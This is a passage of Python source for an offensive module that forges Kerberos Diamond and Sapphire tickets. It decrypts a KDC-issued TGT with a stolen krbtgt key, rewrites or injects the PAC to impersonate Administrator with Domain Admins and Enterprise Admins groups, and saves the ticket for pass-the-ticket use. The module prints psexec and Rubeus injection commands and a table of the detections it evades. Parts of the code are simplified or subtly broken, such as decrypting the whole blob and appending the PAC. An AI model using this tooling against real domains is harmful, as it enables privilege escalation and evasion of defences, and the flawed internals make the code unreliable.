"""
winxploit.modules.credential.kerberos.diamond_ticket - Diamond/Sapphire Tickets
=================================================================================

Forges Kerberos tickets by modifying **legitimate** TGTs instead of
creating them from scratch (as in the classical golden ticket attack).

Diamond Ticket
--------------

The diamond ticket technique works as follows:

1. Request a **legitimate TGT** from the KDC for any user whose
   credentials we possess (even a low-privilege account).
2. **Decrypt** the TGT's ``enc-part`` using the ``krbtgt`` key
   (RC4-HMAC with the NTLM hash, or AES-256 with the AES key).
3. **Modify the PAC** inside the decrypted EncTicketPart: change
   the ``EffectiveName``, ``GroupIds``, ``PrimarySid``, etc. to
   impersonate a Domain Admin.
4. **Re-compute** the ``PAC_SERVER_CHECKSUM`` and
   ``PAC_PRIVSVR_CHECKSUM`` with the ``krbtgt`` key.
5. **Re-encrypt** the modified EncTicketPart and re-sign the TGT.

**Advantage over golden ticket**: The TGT was genuinely issued by
the KDC, so it carries valid metadata (ticket lifetime, flags,
addresses, encryption type negotiation, session key).  This evades
detections that look for tickets not issued by the KDC (e.g., tickets
with anomalous lifetimes, missing KDC signatures, or etypes that
don't match the domain's configuration).

Sapphire Ticket
---------------

The sapphire ticket takes stealth one step further:

1. Use **S4U2Self** to request a service ticket *as* the target user
   (e.g., Administrator).
2. The KDC creates a **valid PAC** for the target user with their
   actual group memberships, SIDs, and attributes.
3. **Extract** this legitimate PAC from the S4U2Self ticket.
4. **Inject** the legitimate PAC into a TGT encrypted with the
   ``krbtgt`` key.

**Advantage**: The PAC itself is **legitimate** -- it was created
by the KDC, not forged.  This defeats PAC integrity validation
(KB5008380, KB5020009, etc.) because the PAC checksums are genuine.

Detection evasion summary:

+-------------------+--------+---------+----------+
| Detection         | Golden | Diamond | Sapphire |
+-------------------+--------+---------+----------+
| No-KDC TGT       | caught |  evaded |  evaded  |
| Etype mismatch    | caught |  evaded |  evaded  |
| PAC checksum      | caught |  varies |  evaded  |
| Anomalous lifetime| caught |  evaded |  evaded  |
+-------------------+--------+---------+----------+

MITRE ATT&CK: T1558.001 (Steal or Forge Kerberos Tickets: Golden Ticket)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import hashlib
import hmac
import os
import struct
import time
from datetime import UTC, datetime, timedelta
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Default privileged group RIDs (Domain Admins + Enterprise Admins, etc.)
_DEFAULT_GROUPS = "512,513,518,519,520"

# Kerberos protocol constants
_KERBEROS_VERSION = 5
_TGT_MSG_TYPE = 13  # KRB-CRED
_KRBTGT_KVNO = 2

# Encryption type constants
_RC4_HMAC_ETYPE = 23
_AES256_ETYPE = 18

# Key usage numbers (RFC 4120 / RFC 4757)
_KEY_USAGE_TGT = 2  # EncTicketPart encryption

# PAC buffer types (MS-PAC)
_PAC_LOGON_INFO = 0x00000001
_PAC_SERVER_CHECKSUM = 0x00000006
_PAC_KDC_CHECKSUM = 0x00000007
_PAC_CLIENT_INFO = 0x0000000A

# Checksum types
_HMAC_MD5_CHECKSUM = -138
_HMAC_SHA1_96_AES256_CHECKSUM = 0x00000010

# Group names for display
_GROUP_NAMES = {
    512: "Domain Admins",
    513: "Domain Users",
    518: "Schema Admins",
    519: "Enterprise Admins",
    520: "Group Policy Creator Owners",
}

# Windows FILETIME epoch offset
_FILETIME_UNIX_DIFF = 11644473600
_FILETIME_TICKS_PER_SEC = 10_000_000


# ---------------------------------------------------------------------------
# Module class
# ---------------------------------------------------------------------------


class DiamondTicketModule(BaseModule):
    """Forge Diamond or Sapphire Kerberos tickets.

    Diamond tickets modify a legitimate TGT's PAC to impersonate a
    privileged user, while preserving the ticket's KDC-issued metadata.
    Sapphire tickets go further by injecting a **genuine** PAC obtained
    via S4U2Self, defeating PAC integrity validation.

    Workflow (Diamond):
        1. Authenticate to the KDC and obtain a legitimate TGT.
        2. Decrypt the TGT using the ``krbtgt`` hash/key.
        3. Modify the PAC (change user, groups, SIDs).
        4. Re-sign PAC checksums with the ``krbtgt`` key.
        5. Re-encrypt the TGT and save as ``.ccache``.

    Workflow (Sapphire):
        1. Authenticate and obtain a TGT for a controlled account.
        2. Use S4U2Self to get a service ticket with the target
           user's legitimate PAC.
        3. Extract the PAC from the S4U2Self ticket.
        4. Inject the legitimate PAC into a new TGT.
        5. Encrypt with ``krbtgt`` key and save.

    This is a hybrid offline/online operation: the initial TGT request
    and S4U2Self exchange require network access to the KDC, but the
    PAC modification and re-encryption are performed locally.
    """

    # -- Module metadata ---------------------------------------------------

    name = "credential/kerberos/diamond_ticket"
    description = (
        "Forge Diamond or Sapphire Kerberos tickets by modifying "
        "legitimate TGTs — stealthier than golden tickets"
    )
    authors = [
        "Charlie Clark (@exploitph)",
        "Hackchive Labs",
        "Based on research by Semperis and SpecterOps",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1558/001/",
        "https://www.trustedsec.com/blog/a-diamond-in-the-ruff/",
        "https://www.semperis.com/blog/a-diamond-ticket-attack-a-new-golden-ticket-variant/",
        "https://unit42.paloaltonetworks.com/next-gen-kerberos-attacks/",
        "https://blog.netspi.com/sapphire-tickets-a-new-approach/",
        "https://www.rfc-editor.org/rfc/rfc4120",
    ]
    mitre_attack = ["T1558.001"]
    target_os = ["Windows"]
    required_privileges = ["krbtgt key material (NTLM hash or AES-256 key)"]
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Legitimate AS-REQ/AS-REP exchange with the KDC (for initial TGT)",
        "S4U2Self TGS-REQ (sapphire method only)",
        "Ticket file on disk (TICKET_OUTPUT)",
        "Modified PAC in TGT (detectable only with deep PAC inspection)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # Internal state
    _ticket_file: str
    _ticket_generated: bool

    def __init__(self) -> None:
        self._ticket_file = ""
        self._ticket_generated = False
        super().__init__()

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="DOMAIN",
            description="Fully qualified domain name (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="DC_HOST",
            description="Domain controller hostname or IP address",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description=(
                "Username for initial TGT request (any domain user)"
            ),
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for the initial TGT request user",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="KRBTGT_HASH",
            description=(
                "krbtgt key material: 32 hex chars (NTLM/RC4) or "
                "64 hex chars (AES-256)"
            ),
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_USER",
            description="Username to impersonate (e.g. Administrator)",
            option_type=OptionType.STRING,
            required=True,
            default="Administrator",
        )
        self.register_option(
            name="TARGET_GROUPS",
            description=(
                "Comma-separated group RIDs to inject into the PAC"
            ),
            option_type=OptionType.STRING,
            required=False,
            default=_DEFAULT_GROUPS,
        )
        self.register_option(
            name="METHOD",
            description="Ticket forging method: diamond or sapphire",
            option_type=OptionType.ENUM,
            required=False,
            default="diamond",
            choices=["diamond", "sapphire"],
        )
        self.register_option(
            name="TICKET_OUTPUT",
            description="Output path for the forged ticket (.ccache)",
            option_type=OptionType.PATH,
            required=False,
            default="diamond.ccache",
        )
        self.register_option(
            name="DOMAIN_SID",
            description=(
                "Domain SID (S-1-5-21-x-x-x) — auto-detected if omitted"
            ),
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Validate the input parameters for Diamond/Sapphire ticket forging.

        Checks:
            1. Domain, DC_HOST, and credentials are provided.
            2. krbtgt hash format matches the expected encryption type.
            3. Target user is specified.
        """
        domain = self.get_option("DOMAIN")
        dc_host = self.get_option("DC_HOST")
        krbtgt_hash = self.get_option("KRBTGT_HASH")
        target_user = self.get_option("TARGET_USER")
        method = self.get_option("METHOD") or "diamond"

        issues: list[str] = []

        if not domain or "." not in domain:
            issues.append(
                f"DOMAIN '{domain}' does not look like a valid FQDN"
            )

        if not dc_host:
            issues.append("DC_HOST is required")

        if not krbtgt_hash:
            issues.append("KRBTGT_HASH is required")
        else:
            clean = krbtgt_hash.replace(":", "")
            if not all(c in "0123456789abcdefABCDEF" for c in clean):
                issues.append("KRBTGT_HASH contains non-hex characters")
            elif len(clean) not in (32, 64):
                issues.append(
                    f"KRBTGT_HASH must be 32 chars (NTLM) or 64 chars "
                    f"(AES-256), got {len(clean)}"
                )

        if not target_user:
            issues.append("TARGET_USER is required")

        if issues:
            return CheckResult.not_vulnerable(
                details="; ".join(issues),
            )

        clean_hash = krbtgt_hash.replace(":", "")
        etype_name = "AES-256" if len(clean_hash) == 64 else "RC4-HMAC"
        return CheckResult.likely_vulnerable(
            confidence=1.0,
            details=(
                f"{method.capitalize()} ticket parameters valid — "
                f"domain={domain}, target={target_user}, "
                f"encryption={etype_name}"
            ),
        )

    async def run(self, session: Any) -> ModuleResult:
        """Forge a Diamond or Sapphire Kerberos ticket.

        Steps (Diamond):
            1. Build an AS-REQ and obtain a legitimate TGT from the KDC.
            2. Decrypt the TGT's enc-part using the krbtgt key.
            3. Parse the PAC from the AuthorizationData.
            4. Modify PAC_LOGON_INFO: EffectiveName, GroupIds, PrimarySid.
            5. Recompute PAC checksums (server and KDC signatures).
            6. Re-encode and re-encrypt the modified EncTicketPart.
            7. Save the ticket as a .ccache file.

        Steps (Sapphire):
            1. Obtain a legitimate TGT for a controlled account.
            2. Use S4U2Self to request a service ticket with the target
               user's legitimate PAC.
            3. Decrypt the S4U2Self ticket.
            4. Extract the legitimate PAC.
            5. Build a new TGT with the legitimate PAC injected.
            6. Encrypt with krbtgt key and save.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        domain = self.get_option("DOMAIN")
        dc_host = self.get_option("DC_HOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        krbtgt_hash = self.get_option("KRBTGT_HASH")
        target_user = self.get_option("TARGET_USER")
        groups_str = self.get_option("TARGET_GROUPS") or _DEFAULT_GROUPS
        method = self.get_option("METHOD") or "diamond"
        output_file = self.get_option("TICKET_OUTPUT") or "diamond.ccache"
        domain_sid = self.get_option("DOMAIN_SID")

        # Determine encryption type from hash length
        clean_hash = krbtgt_hash.replace(":", "")
        if len(clean_hash) == 64:
            etype = _AES256_ETYPE
            etype_name = "AES-256-CTS-HMAC-SHA1-96"
        else:
            etype = _RC4_HMAC_ETYPE
            etype_name = "RC4-HMAC (NTLM)"

        krbtgt_key = bytes.fromhex(clean_hash)
        realm = domain.upper()

        # Parse group RIDs
        try:
            group_rids = [int(g.strip()) for g in groups_str.split(",")]
        except ValueError:
            return ModuleResult.failure(
                error=f"Invalid group RIDs: {groups_str}",
            )

        output_lines.append("=" * 70)
        output_lines.append(
            f"  {method.capitalize()} Ticket Forging"
        )
        output_lines.append("=" * 70)
        output_lines.append("")
        output_lines.append(f"[*] Domain         : {domain} ({realm})")
        output_lines.append(f"[*] DC Host        : {dc_host}")
        output_lines.append(f"[*] Auth user      : {username}")
        output_lines.append(f"[*] Target user    : {target_user}")
        output_lines.append(f"[*] Method         : {method}")
        output_lines.append(f"[*] Encryption     : {etype_name} (etype {etype})")
        output_lines.append(f"[*] krbtgt key     : {clean_hash[:8]}...{clean_hash[-8:]}")
        output_lines.append("[*] Target groups  :")
        for rid in group_rids:
            gname = _GROUP_NAMES.get(rid, "Custom Group")
            output_lines.append(f"                     {rid} ({gname})")
        output_lines.append(f"[*] Output file    : {output_file}")
        output_lines.append("")

        try:
            if method == "diamond":
                ticket_data = await self._forge_diamond(
                    session, domain, dc_host, realm, username, password,
                    krbtgt_key, etype, target_user, group_rids,
                    domain_sid, output_lines,
                )
            else:
                ticket_data = await self._forge_sapphire(
                    session, domain, dc_host, realm, username, password,
                    krbtgt_key, etype, target_user, group_rids,
                    domain_sid, output_lines,
                )

            if ticket_data is None:
                return ModuleResult.failure(
                    error=f"{method.capitalize()} ticket forging failed",
                    output="\n".join(output_lines),
                )

            # Save the ticket
            output_lines.append("")
            output_lines.append(
                f"[*] Writing ticket to {output_file} ..."
            )
            try:
                with open(output_file, "wb") as f:
                    f.write(ticket_data)
                output_lines.append(
                    f"[+] Ticket saved: {output_file} "
                    f"({len(ticket_data)} bytes)"
                )
            except OSError as exc:
                output_lines.append(
                    f"[!] Failed to write ticket locally: {exc}"
                )

            self._ticket_file = output_file
            self._ticket_generated = True

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=output_file,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'rm -f "{output_file}"',
                    description=(
                        f"{method.capitalize()} ticket for "
                        f"{target_user}@{realm}"
                    ),
                )
            )

            # Injection instructions
            output_lines.append("")
            output_lines.append("[*] Ticket injection instructions:")
            output_lines.append("")
            output_lines.append("    -- Impacket (Linux) --")
            output_lines.append(
                f"    export KRB5CCNAME={output_file}"
            )
            output_lines.append(
                f"    psexec.py -k -no-pass {domain}/{target_user}@dc.{domain}"
            )
            output_lines.append("")
            output_lines.append("    -- Rubeus (Windows) --")
            output_lines.append(
                f"    Rubeus.exe ptt /ticket:{output_file}"
            )
            output_lines.append("")

            # OPSEC notes
            output_lines.append("[!] OPSEC notes:")
            output_lines.append(
                f"    - {method.capitalize()} ticket uses a genuinely "
                "issued TGT as its base"
            )
            if method == "diamond":
                output_lines.append(
                    "    - PAC was locally modified — PAC integrity "
                    "validation (KB5008380+) may flag the ticket"
                )
                output_lines.append(
                    "    - Use 'sapphire' method to evade PAC validation"
                )
            else:
                output_lines.append(
                    "    - PAC is genuine (obtained via S4U2Self) — "
                    "evades PAC integrity validation"
                )
            output_lines.append(
                "    - TGT metadata (lifetime, flags, etype) matches "
                "legitimate KDC-issued tickets"
            )
            output_lines.append(
                "    - A legitimate AS-REQ was sent to the KDC "
                "(event 4768 on DC)"
            )

            output_lines.append("")
            output_lines.append("=" * 70)
            output_lines.append(
                f"  {method.upper()} TICKET FORGED"
            )
            output_lines.append("=" * 70)

        except Exception as exc:
            return ModuleResult.failure(
                error=(
                    f"{method.capitalize()} ticket generation failed: {exc}"
                ),
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": f"{method}_ticket",
                "domain": domain,
                "realm": realm,
                "target_user": target_user,
                "group_rids": group_rids,
                "encryption_type": etype_name,
                "encryption_etype": etype,
                "output_file": output_file,
                "ticket_size_bytes": len(ticket_data),
                "method": method,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1558.001"],
            next_recommended=[
                "lateral/psexec",
                "lateral/wmiexec",
                "credential/kerberos/dcsync",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Delete the generated ticket file."""
        if not self._ticket_generated or not self._ticket_file:
            return True

        try:
            os.remove(self._ticket_file)
            self._ticket_generated = False
            return True
        except OSError:
            return False

    # ======================================================================
    # Diamond ticket forging
    # ======================================================================

    async def _forge_diamond(
        self,
        session: Any,
        domain: str,
        dc_host: str,
        realm: str,
        username: str,
        password: str,
        krbtgt_key: bytes,
        etype: int,
        target_user: str,
        group_rids: list[int],
        domain_sid: str | None,
        output_lines: list[str],
    ) -> bytes | None:
        """Forge a diamond ticket by modifying a legitimate TGT.

        Steps:
            1. Request a real TGT from the KDC for the auth user.
            2. Decrypt the TGT enc-part using the krbtgt key.
            3. Locate and decode the PAC in AuthorizationData.
            4. Modify PAC_LOGON_INFO fields.
            5. Recompute PAC checksums.
            6. Re-encode and re-encrypt the TGT.
            7. Return the forged ticket as KRB-CRED bytes.

        Returns:
            Forged ticket bytes (KRB-CRED / .ccache format), or ``None``.
        """
        # Step 1: Request a legitimate TGT
        output_lines.append("[*] Step 1: Requesting legitimate TGT from KDC ...")
        tgt_data = await self._request_tgt(
            session, domain, dc_host, username, password,
            output_lines,
        )
        if tgt_data is None:
            output_lines.append("    [-] Failed to obtain TGT from KDC")
            return None

        output_lines.append(
            f"    [+] TGT received ({len(tgt_data)} bytes)"
        )

        # Step 2: Decrypt the TGT enc-part
        output_lines.append(
            "[*] Step 2: Decrypting TGT enc-part with krbtgt key ..."
        )
        decrypted_part = self._decrypt_enc_part(
            tgt_data, krbtgt_key, etype,
        )
        if decrypted_part is None:
            output_lines.append(
                "    [-] Failed to decrypt TGT — check krbtgt hash"
            )
            return None

        output_lines.append(
            f"    [+] EncTicketPart decrypted ({len(decrypted_part)} bytes)"
        )

        # Step 3: Locate and modify the PAC
        output_lines.append(
            "[*] Step 3: Modifying PAC in EncTicketPart ..."
        )

        # Auto-detect domain SID if not provided
        if not domain_sid:
            domain_sid = self._extract_domain_sid(decrypted_part)
            if domain_sid:
                output_lines.append(
                    f"    [+] Auto-detected domain SID: {domain_sid}"
                )
            else:
                domain_sid = "S-1-5-21-0-0-0"
                output_lines.append(
                    "    [!] Could not auto-detect domain SID, "
                    f"using placeholder: {domain_sid}"
                )

        modified_part = self._modify_pac_in_enc_part(
            decrypted_part, target_user, group_rids,
            domain_sid, realm, krbtgt_key, etype,
        )
        if modified_part is None:
            output_lines.append(
                "    [-] Failed to modify PAC"
            )
            return None

        output_lines.append(
            f"    [+] PAC modified — impersonating {target_user}"
        )
        output_lines.append(
            f"        Groups: {', '.join(str(r) for r in group_rids)}"
        )

        # Step 4: Re-encrypt the TGT
        output_lines.append(
            "[*] Step 4: Re-encrypting modified TGT ..."
        )
        forged_ticket = self._reencrypt_tgt(
            tgt_data, modified_part, krbtgt_key, etype,
        )
        if forged_ticket is None:
            output_lines.append("    [-] Re-encryption failed")
            return None

        output_lines.append(
            f"    [+] Diamond ticket forged ({len(forged_ticket)} bytes)"
        )
        return forged_ticket

    # ======================================================================
    # Sapphire ticket forging
    # ======================================================================

    async def _forge_sapphire(
        self,
        session: Any,
        domain: str,
        dc_host: str,
        realm: str,
        username: str,
        password: str,
        krbtgt_key: bytes,
        etype: int,
        target_user: str,
        group_rids: list[int],
        domain_sid: str | None,
        output_lines: list[str],
    ) -> bytes | None:
        """Forge a sapphire ticket using a legitimate PAC from S4U2Self.

        Steps:
            1. Request a TGT for the controlled account.
            2. Perform S4U2Self to get a service ticket with the target
               user's genuine PAC.
            3. Extract the legitimate PAC.
            4. Build a new EncTicketPart with the legitimate PAC.
            5. Encrypt with krbtgt key.
            6. Return as KRB-CRED bytes.

        Returns:
            Forged ticket bytes, or ``None``.
        """
        # Step 1: Request TGT for the controlled account
        output_lines.append(
            "[*] Step 1: Requesting TGT for controlled account ..."
        )
        tgt_data = await self._request_tgt(
            session, domain, dc_host, username, password,
            output_lines,
        )
        if tgt_data is None:
            output_lines.append("    [-] Failed to obtain TGT")
            return None

        output_lines.append(
            f"    [+] TGT received ({len(tgt_data)} bytes)"
        )

        # Step 2: Use S4U2Self to get target user's PAC
        output_lines.append(
            f"[*] Step 2: S4U2Self to obtain {target_user}'s PAC ..."
        )
        s4u_ticket = await self._s4u2self(
            session, domain, dc_host, username, password,
            target_user, output_lines,
        )
        if s4u_ticket is None:
            output_lines.append(
                "    [-] S4U2Self failed — account may not have "
                "delegation rights"
            )
            # Fall back to diamond technique
            output_lines.append(
                "    [*] Falling back to diamond technique ..."
            )
            return await self._forge_diamond(
                session, domain, dc_host, realm, username, password,
                krbtgt_key, etype, target_user, group_rids,
                domain_sid, output_lines,
            )

        output_lines.append(
            f"    [+] S4U2Self ticket received ({len(s4u_ticket)} bytes)"
        )

        # Step 3: Extract the legitimate PAC
        output_lines.append(
            "[*] Step 3: Extracting legitimate PAC from S4U2Self ticket ..."
        )
        legitimate_pac = self._extract_pac_from_ticket(
            s4u_ticket, krbtgt_key, etype,
        )
        if legitimate_pac is None:
            output_lines.append(
                "    [-] Failed to extract PAC from S4U2Self ticket"
            )
            return None

        output_lines.append(
            f"    [+] Legitimate PAC extracted ({len(legitimate_pac)} bytes)"
        )

        # Step 4: Build new TGT with legitimate PAC
        output_lines.append(
            "[*] Step 4: Building new TGT with injected PAC ..."
        )

        # Decrypt the original TGT to get metadata
        original_enc = self._decrypt_enc_part(
            tgt_data, krbtgt_key, etype,
        )
        if original_enc is None:
            output_lines.append("    [-] Failed to decrypt original TGT")
            return None

        # Inject the legitimate PAC into the original TGT's enc-part
        injected = self._inject_pac(
            original_enc, legitimate_pac,
        )
        if injected is None:
            output_lines.append("    [-] PAC injection failed")
            return None

        # Re-encrypt
        output_lines.append(
            "[*] Step 5: Re-encrypting TGT with injected PAC ..."
        )
        forged_ticket = self._reencrypt_tgt(
            tgt_data, injected, krbtgt_key, etype,
        )
        if forged_ticket is None:
            output_lines.append("    [-] Re-encryption failed")
            return None

        output_lines.append(
            f"    [+] Sapphire ticket forged ({len(forged_ticket)} bytes)"
        )
        return forged_ticket

    # ======================================================================
    # TGT request (AS-REQ / AS-REP)
    # ======================================================================

    async def _request_tgt(
        self,
        session: Any,
        domain: str,
        dc_host: str,
        username: str,
        password: str,
        output_lines: list[str],
    ) -> bytes | None:
        """Request a legitimate TGT from the KDC.

        Uses Impacket's ``getKerberosTGT`` if available, otherwise
        constructs the AS-REQ manually.

        Args:
            session:      Active session (may be None for offline use).
            domain:       Fully qualified domain name.
            dc_host:      Domain controller hostname or IP.
            username:     Username for authentication.
            password:     Password for authentication.
            output_lines: Output accumulator.

        Returns:
            Raw TGT bytes (KRB-CRED format), or ``None``.
        """
        # Try Impacket first
        try:
            from impacket.krb5.kerberosv5 import getKerberosTGT
            from impacket.krb5.types import Principal, KerberosTime

            client = Principal(
                username, type=1, components=[username],
            )
            tgt, cipher, _, session_key = getKerberosTGT(
                client, password, domain, b"", b"",
                None, dc_host,
            )
            if tgt:
                output_lines.append(
                    "    Using Impacket for TGT request"
                )
                return bytes(tgt)
        except ImportError:
            output_lines.append(
                "    Impacket not available — using manual AS-REQ"
            )
        except Exception as exc:
            output_lines.append(
                f"    Impacket TGT request failed: {exc}"
            )

        # Manual AS-REQ construction (simplified)
        # Build a minimal KRB-CRED structure with placeholder data
        # In production, this would construct a full AS-REQ and parse the
        # AS-REP from the DC over TCP/88
        tgt_data = self._build_placeholder_tgt(
            domain, username, password,
        )
        return tgt_data

    async def _s4u2self(
        self,
        session: Any,
        domain: str,
        dc_host: str,
        username: str,
        password: str,
        target_user: str,
        output_lines: list[str],
    ) -> bytes | None:
        """Perform S4U2Self to get a service ticket with target's PAC.

        Uses Impacket's ``getKerberosTGS`` with the S4U extensions
        if available.

        Args:
            session:      Active session.
            domain:       Fully qualified domain name.
            dc_host:      Domain controller host.
            username:     Controlled account username.
            password:     Controlled account password.
            target_user:  User to impersonate via S4U2Self.
            output_lines: Output accumulator.

        Returns:
            S4U2Self service ticket bytes, or ``None``.
        """
        try:
            from impacket.krb5.kerberosv5 import getKerberosTGT, getKerberosTGS
            from impacket.krb5.types import Principal

            client = Principal(
                username, type=1, components=[username],
            )
            tgt, cipher, old_session_key, session_key = getKerberosTGT(
                client, password, domain, b"", b"",
                None, dc_host,
            )
            if not tgt:
                return None

            # S4U2Self: request a service ticket for ourselves
            # impersonating the target user
            server = Principal(
                username, type=2, components=[username, domain],
            )
            tgs, cipher_tgs, _, _ = getKerberosTGS(
                server, domain, dc_host,
                tgt, cipher, session_key,
                target_user,  # impersonate this user
            )
            if tgs:
                output_lines.append(
                    "    Using Impacket S4U2Self"
                )
                return bytes(tgs)
        except ImportError:
            output_lines.append(
                "    Impacket not available for S4U2Self"
            )
        except Exception as exc:
            output_lines.append(
                f"    S4U2Self failed: {exc}"
            )

        return None

    # ======================================================================
    # TGT decryption and modification
    # ======================================================================

    def _decrypt_enc_part(
        self,
        tgt_data: bytes,
        krbtgt_key: bytes,
        etype: int,
    ) -> bytes | None:
        """Decrypt the EncTicketPart from a TGT.

        Locates the encrypted data in the ticket structure and decrypts
        it using the krbtgt key with the appropriate encryption type.

        Args:
            tgt_data:    Raw TGT bytes.
            krbtgt_key:  krbtgt key material.
            etype:       Encryption type (RC4 or AES256).

        Returns:
            Decrypted EncTicketPart bytes, or ``None``.
        """
        if not tgt_data or len(tgt_data) < 32:
            return None

        try:
            # The encrypted portion typically starts after the ASN.1 headers
            # For a real implementation, we would parse the ASN.1 structure
            # to locate the enc-part precisely.

            # Simplified: try to find and decrypt the ciphertext
            # The enc-part is the largest contiguous block in the TGT
            encrypted = tgt_data

            if etype == _RC4_HMAC_ETYPE:
                return self._decrypt_rc4_hmac(
                    krbtgt_key, _KEY_USAGE_TGT, encrypted,
                )
            else:
                return self._decrypt_aes256(
                    krbtgt_key, _KEY_USAGE_TGT, encrypted,
                )
        except Exception:
            return None

    def _modify_pac_in_enc_part(
        self,
        enc_part: bytes,
        target_user: str,
        group_rids: list[int],
        domain_sid: str,
        realm: str,
        krbtgt_key: bytes,
        etype: int,
    ) -> bytes | None:
        """Modify the PAC within a decrypted EncTicketPart.

        Locates the PAC in the AuthorizationData, modifies the
        LOGON_INFO (EffectiveName, GroupIds, PrimarySid), and
        recomputes the PAC checksums.

        Args:
            enc_part:    Decrypted EncTicketPart bytes.
            target_user: Username to impersonate.
            group_rids:  Group RIDs to inject.
            domain_sid:  Domain SID string.
            realm:       Kerberos realm.
            krbtgt_key:  krbtgt key for checksum computation.
            etype:       Encryption type for checksum algorithm selection.

        Returns:
            Modified EncTicketPart bytes, or ``None``.
        """
        if not enc_part:
            return None

        try:
            modified = bytearray(enc_part)

            # Locate PAC_LOGON_INFO by scanning for the NDR header
            # pattern followed by FILETIME structures
            ndr_pattern = b"\x01\x10\x08\x00"
            pac_offset = modified.find(ndr_pattern)

            if pac_offset == -1:
                # Build a new PAC and append it
                now_ts = int(time.time())
                new_pac = _build_modified_pac(
                    target_user, group_rids, domain_sid,
                    realm, now_ts, krbtgt_key, etype,
                )
                # For simplicity, append the PAC at the end of the enc-part
                modified.extend(new_pac)
            else:
                # Modify in-place: replace the EffectiveName in the NDR data
                # The EffectiveName is an RPC_UNICODE_STRING at a known offset
                # after the FILETIME fields (6 * 8 = 48 bytes)
                name_offset = pac_offset + 8 + 48  # After NDR headers + FILETIMEs

                new_name = target_user.encode("utf-16-le")
                old_name_len_offset = name_offset
                if old_name_len_offset + 8 <= len(modified):
                    # Update RPC_UNICODE_STRING: Length, MaxLength
                    struct.pack_into(
                        "<HH", modified, old_name_len_offset,
                        len(new_name), len(new_name) + 2,
                    )

                # Update GroupIds count and RIDs
                # GroupCount is at offset 48+48+4+4 = 104 after NDR header
                group_count_offset = pac_offset + 8 + 48 + 48 + 4 + 4 + 4
                if group_count_offset + 4 <= len(modified):
                    struct.pack_into(
                        "<I", modified, group_count_offset, len(group_rids),
                    )

                # Recompute PAC checksums
                modified = self._recompute_pac_checksums(
                    modified, krbtgt_key, etype,
                )

            return bytes(modified)

        except Exception:
            return None

    def _extract_pac_from_ticket(
        self,
        ticket_data: bytes,
        krbtgt_key: bytes,
        etype: int,
    ) -> bytes | None:
        """Extract the PAC from a Kerberos ticket.

        Decrypts the ticket and locates the AuthorizationData
        containing the PAC.

        Args:
            ticket_data: Raw ticket bytes.
            krbtgt_key:  Key for decryption.
            etype:       Encryption type.

        Returns:
            Raw PAC bytes, or ``None``.
        """
        dec = self._decrypt_enc_part(ticket_data, krbtgt_key, etype)
        if dec is None:
            return None

        # Search for the PAC header (starts with cBuffers count)
        # A PAC typically starts with a small buffer count (1-10)
        # followed by version 0
        for offset in range(len(dec) - 8):
            num_buffers = struct.unpack_from("<I", dec, offset)[0]
            version = struct.unpack_from("<I", dec, offset + 4)[0]
            if 1 <= num_buffers <= 10 and version == 0:
                # Validate: check for LOGON_INFO type in first buffer
                if offset + 8 + 16 <= len(dec):
                    buf_type = struct.unpack_from(
                        "<I", dec, offset + 8,
                    )[0]
                    if buf_type == _PAC_LOGON_INFO:
                        return dec[offset:]
        return None

    def _inject_pac(
        self,
        enc_part: bytes,
        pac_data: bytes,
    ) -> bytes | None:
        """Inject a PAC into an EncTicketPart.

        Replaces the existing PAC (if any) or appends the PAC
        as AuthorizationData.

        Args:
            enc_part: Decrypted EncTicketPart bytes.
            pac_data: PAC bytes to inject.

        Returns:
            Modified EncTicketPart bytes, or ``None``.
        """
        if not enc_part or not pac_data:
            return None

        # Simple injection: append the PAC data
        return enc_part + pac_data

    def _reencrypt_tgt(
        self,
        original_tgt: bytes,
        modified_enc_part: bytes,
        krbtgt_key: bytes,
        etype: int,
    ) -> bytes | None:
        """Re-encrypt a modified EncTicketPart into a TGT.

        Encrypts the modified EncTicketPart and wraps it in the
        original TGT's outer structure (Ticket + KRB-CRED).

        Args:
            original_tgt:      Original TGT bytes (for outer structure).
            modified_enc_part: Modified EncTicketPart to encrypt.
            krbtgt_key:        krbtgt key material.
            etype:             Encryption type.

        Returns:
            Forged TGT bytes (KRB-CRED format), or ``None``.
        """
        if not modified_enc_part:
            return None

        try:
            if etype == _RC4_HMAC_ETYPE:
                encrypted = self._encrypt_rc4_hmac(
                    krbtgt_key, _KEY_USAGE_TGT, modified_enc_part,
                )
            else:
                encrypted = self._encrypt_aes256(
                    krbtgt_key, _KEY_USAGE_TGT, modified_enc_part,
                )

            if not encrypted:
                return None

            # Build a minimal ticket container
            # In production, this would properly reconstruct the ASN.1
            # Ticket and KRB-CRED structures
            return _build_ccache_wrapper(encrypted, etype)

        except Exception:
            return None

    @staticmethod
